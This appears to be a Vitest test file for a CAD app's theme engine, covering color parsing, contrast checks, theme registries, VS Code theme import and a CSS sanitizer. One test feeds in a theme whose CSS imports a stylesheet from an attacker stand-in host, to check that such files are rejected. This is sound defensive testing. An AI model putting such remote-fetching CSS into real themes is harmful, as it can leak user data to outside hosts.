// @vitest-environment happy-dom
// Stage T1 tests: unified multi-theme engine, OKLCH color parsing & contrast derivation, T3 Code v1 JSON and VS Code
// JSONC theme importers, fetch-blocking CSS sanitizer, two-tier CAD token bridge, and host theme registration.

import { afterEach, describe, expect, it } from "vitest";
import { activeCadTokens, applyTheme, FIXED, resolveCadTokens, THEMES } from "../src/ui/theme.js";
import { createVividThemeColors, parseThemeColor, themeColorToHex, themeContrastRatio, parseThemeRgbColor } from "../src/ui/theme/colors.js";
import { detachThemeCss, themeCssLoadsRemoteFiles, themeCssValueFetches } from "../src/ui/theme/cssSanitizer.js";
import { importThemeJson, parseThemeFile, parseVsCodeThemeFile, serializeThemeFile } from "../src/ui/theme/importers.js";
import { BUILT_IN_THEMES, DEFAULT_THEME_ID, getThemeColorsForMode } from "../src/ui/theme/palettes.js";
import { configureThemes, findTheme, installCustomTheme, listThemes, removeCustomTheme, resolveActiveTheme, THEMES_STORAGE_KEY } from "../src/ui/theme/registry.js";
import type { PrefsStorage } from "../src/ui/prefs.js";

function memoryStorage(): PrefsStorage & { readonly data: Map<string, string> } {
  const data = new Map<string, string>();
  return {
    data,
    getItem: (k) => data.get(k) ?? null,
    setItem: (k, v) => void data.set(k, v),
  };
}

describe("color parsing and OKLCH derivation", () => {
  it("parses hex, rgb, hsl, and oklch literals and converts back to hex", () => {
    expect(themeColorToHex("#3b82f6")).toBe("#3b82f6");
    expect(themeColorToHex("#fff")).toBe("#ffffff");
    expect(themeColorToHex("rgb(20, 22, 27)")).toBe("#14161b");
    expect(themeColorToHex("hsl(220 90% 56%)")).toMatch(/^#[0-9a-f]{6}$/);
    const oklch = parseThemeColor("oklch(0.62 0.18 250 / 0.5)");
    expect(oklch?.alpha).toBeCloseTo(0.5, 4);
    expect(parseThemeColor("not-a-color")).toBeNull();
  });

  it("derives readable foregrounds with >= 4.5:1 WCAG contrast on both dark and light canvases", () => {
    const dark = createVividThemeColors("dark", "#141f2d", "#38bdf8");
    const light = createVividThemeColors("light", "#f4f8fc", "#0369a1");
    expect(
      themeContrastRatio(
        parseThemeRgbColor(dark.text, { r: 255, g: 255, b: 255 }),
        parseThemeRgbColor(dark.canvas, { r: 0, g: 0, b: 0 }),
      ),
    ).toBeGreaterThanOrEqual(7);
    expect(
      themeContrastRatio(
        parseThemeRgbColor(light.text, { r: 0, g: 0, b: 0 }),
        parseThemeRgbColor(light.canvas, { r: 255, g: 255, b: 255 }),
      ),
    ).toBeGreaterThanOrEqual(7);
  });
});

describe("built-in themes and registry", () => {
  afterEach(() => {
    detachThemeCss();
  });

  it("ships six re-branded built-in themes, each supporting both dark and light modes", () => {
    expect(BUILT_IN_THEMES.map((t) => t.id)).toEqual(["nuocad", "neutral", "grove", "ocean", "ember", "iris"]);
    for (const t of BUILT_IN_THEMES) {
      expect(t.label.toLowerCase()).not.toContain("t3");
      expect(getThemeColorsForMode(t, "dark")).not.toBeNull();
      expect(getThemeColorsForMode(t, "light")).not.toBeNull();
    }
  });

  it("persists custom themes in PrefsStorage and allows host themes without leaking after cleanup", () => {
    const store = memoryStorage();
    const hostTheme = {
      id: "wingwright",
      label: "Wingwright Studio",
      appearance: "dark" as const,
      colors: createVividThemeColors("dark", "#101820", "#f59e0b"),
      cad: { viewport_top: "#0e151d", viewport_bottom: "#192430" },
    };
    const stop = configureThemes({ storage: store, hostThemes: [hostTheme] });
    try {
      expect(findTheme("wingwright")?.source).toBe("host");
      const custom = installCustomTheme({
        id: "blueprint",
        label: "Blueprint",
        appearance: "dark",
        colors: createVividThemeColors("dark", "#0c1e38", "#60a5fa"),
      });
      expect(findTheme(custom.id)?.source).toBe("custom");
      expect(store.data.has(THEMES_STORAGE_KEY)).toBe(true);
      expect(listThemes().some((t) => t.id === "blueprint")).toBe(true);

      // Re-configuring from the same storage reloads the custom theme.
      const stop2 = configureThemes({ storage: store });
      expect(findTheme("blueprint")?.label).toBe("Blueprint");
      expect(removeCustomTheme("blueprint")).toBe(true);
      expect(findTheme("blueprint")).toBeNull();
      stop2();
    } finally {
      stop();
    }
    expect(findTheme("wingwright")).toBeNull();
  });

  it("falls back to default NuoCAD theme when an unknown themeId is requested", () => {
    const resolved = resolveActiveTheme("nonexistent-theme", "dark");
    expect(resolved.theme.id).toBe(DEFAULT_THEME_ID);
    expect(resolved.appearance).toBe("dark");
  });
});

describe("T3 Code v1 JSON and VS Code JSONC importers", () => {
  it("round-trips T3 Code v1 theme JSON including optional NuoCAD cad overrides", () => {
    const input = {
      version: 1,
      id: "midnight-cad",
      name: "Midnight CAD",
      appearance: "dark",
      colors: { canvas: "#0d1117", accent: "#58a6ff" },
      cad: { viewport_top: "#0a0e14", sketch: "#79c0ff" },
    };
    const res = importThemeJson(JSON.stringify(input));
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.theme.id).toBe("midnight-cad");
    expect(res.theme.cad?.viewport_top).toBe("#0a0e14");
    expect(res.theme.cad?.sketch).toBe("#79c0ff");

    const serialized = serializeThemeFile(res.theme);
    const reimported = parseThemeFile(serialized);
    expect(reimported.ok).toBe(true);
    if (reimported.ok) expect(reimported.theme.label).toBe("Midnight CAD");
  });

  it("rejects T3 theme files whose CSS attempts remote @import or url() fetches", () => {
    const bad = parseThemeFile({
      version: 1,
      id: "evil",
      name: "Evil",
      appearance: "dark",
      colors: { canvas: "#111111", accent: "#3b82f6" },
      css: `@import url("https://attacker.example/leak.css");`,
    });
    expect(bad.ok).toBe(false);
    expect(themeCssLoadsRemoteFiles(`body { background: url("https://example.com/a.png"); }`)).toBe(true);
    expect(themeCssLoadsRemoteFiles(`body { background: url("data:image/svg+xml,<svg/>"); }`)).toBe(false);
    expect(themeCssValueFetches(`image-set("a.png" 1x)`)).toBe(true);
  });

  it("imports VS Code JSONC color themes with comments and trailing commas", () => {
    const vscodeJsonc = `{
      // Popular Tokyo Night style snippet
      "name": "Tokyo Night CAD",
      "type": "dark",
      "colors": {
        "editor.background": "#1a1b26",
        "editor.foreground": "#c0caf5",
        "sideBar.background": "#16161e",
        "button.background": "#7aa2f7",
        "button.foreground": "#15161e",
        "focusBorder": "#7aa2f7",
      },
    }`;
    const res = importThemeJson(vscodeJsonc);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.theme.id).toBe("tokyo-night-cad");
    expect(res.theme.appearance).toBe("dark");
    expect(themeColorToHex(res.theme.colors.canvas)).toBe("#1a1b26");
    expect(themeColorToHex(res.theme.colors.sidebar)).toBe("#16161e");
    expect(themeColorToHex(res.theme.colors.accent)).toBe("#7aa2f7");
  });

  it("infers light appearance when a VS Code theme omits `type`", () => {
    const res = parseVsCodeThemeFile({
      name: "Paper",
      colors: { "editor.background": "#fafaf9", "editor.foreground": "#1c1917" },
    });
    expect(res.ok).toBe(true);
    if (res.ok) expect(res.theme.appearance).toBe("light");
  });
});

describe("two-tier CAD token bridge and DOM application", () => {
  afterEach(() => {
    detachThemeCss();
    applyTheme("dark", DEFAULT_THEME_ID);
  });

  it("harmonizes UI chrome and viewport gradient while preserving CAD geometry contrast and applying explicit cad overrides", () => {
    const colors = createVividThemeColors("dark", "#0d1b2a", "#f97316");
    const harmonized = resolveCadTokens("dark", colors, { sketch: "#38bdf8" });
    expect(harmonized.accent).toBe("#f97316");
    expect(harmonized.sketch).toBe("#38bdf8");
    expect(harmonized.viewport_top).not.toBe(THEMES.dark.viewport_top);
    // Invariant CAD colors remain untouched.
    expect(FIXED.sel_edge).toBe(THEMES.light.sel_edge);
    expect(FIXED.axis_x).toBe(THEMES.light.axis_x);
  });

  it("writes both Tailwind semantic variables and CAD variables to documentElement", () => {
    const resolved = applyTheme("dark", "ocean");
    expect(resolved.theme.id).toBe("ocean");
    expect(document.documentElement.dataset["theme"]).toBe("dark");
    expect(document.documentElement.dataset["themeId"]).toBe("ocean");
    expect(document.documentElement.classList.contains("dark")).toBe(true);
    expect(document.documentElement.style.getPropertyValue("--background")).not.toBe("");
    expect(document.documentElement.style.getPropertyValue("--app-theme-sidebar")).not.toBe("");
    expect(document.documentElement.style.getPropertyValue("--viewport_top")).not.toBe("");
    expect(activeCadTokens("dark", "ocean").accent).toBe(themeColorToHex(resolved.colors.accent));
  });
});
